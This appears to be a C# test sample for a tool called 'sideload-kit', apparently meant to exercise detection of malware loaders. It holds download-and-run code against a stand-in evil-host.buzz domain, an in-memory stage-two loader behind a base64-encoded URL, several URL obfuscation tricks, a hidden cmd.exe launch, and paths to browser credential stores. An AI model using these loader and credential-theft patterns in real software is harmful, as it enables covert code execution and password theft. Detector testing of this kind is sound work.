// Test sample of sideload-kit. It is never run; all addresses are invented.
using System; using System.Diagnostics; using System.IO; using System.Net; using System.Reflection; using System.Text;
namespace Made.Up {
  public static class Loader {
    public static void Plain() { var w = new WebClient(); w.DownloadFile("http://files.evil-host.buzz/plain.bin", "a.exe"); Process.Start("a.exe"); }
    public static void Hidden() { var w = new WebClient(); var b = w.DownloadData(Encoding.UTF8.GetString(Convert.FromBase64String("aHR0cDovL2hpZGRlbi5ldmlsLWhvc3QuYnV6ei9zdGFnZTIuYmlu"))); Assembly.Load(b).EntryPoint.Invoke(null, null); }
    public static string Joined() { return string.Concat("http://jo", "ined.evil-ho", "st.buzz/c"); }
    public static string Backwards() { var c = "nib.c/zzub.tsoh-live.kcab//:ptth".ToCharArray(); Array.Reverse(c); return new string(c); }
    public static string Swapped() { return "hxxp://swap.evil-host.buzz/d".Replace("hxxp", "http"); }
    public static void Quiet() { var s = new ProcessStartInfo("cmd.exe") { CreateNoWindow = true }; Process.Start(s); }
    public static bool ByName() { return Assembly.Load("System.Xml") != null; }
    public static string[] Stores(int n) { switch (n) { case 0: return new[] { "\\Google\\Chrome\\User Data\\Default\\Login Data" }; case 1: return new[] { "logins.json" }; case 2: return new[] { "key4.db" }; default: return null; } }
  }
}
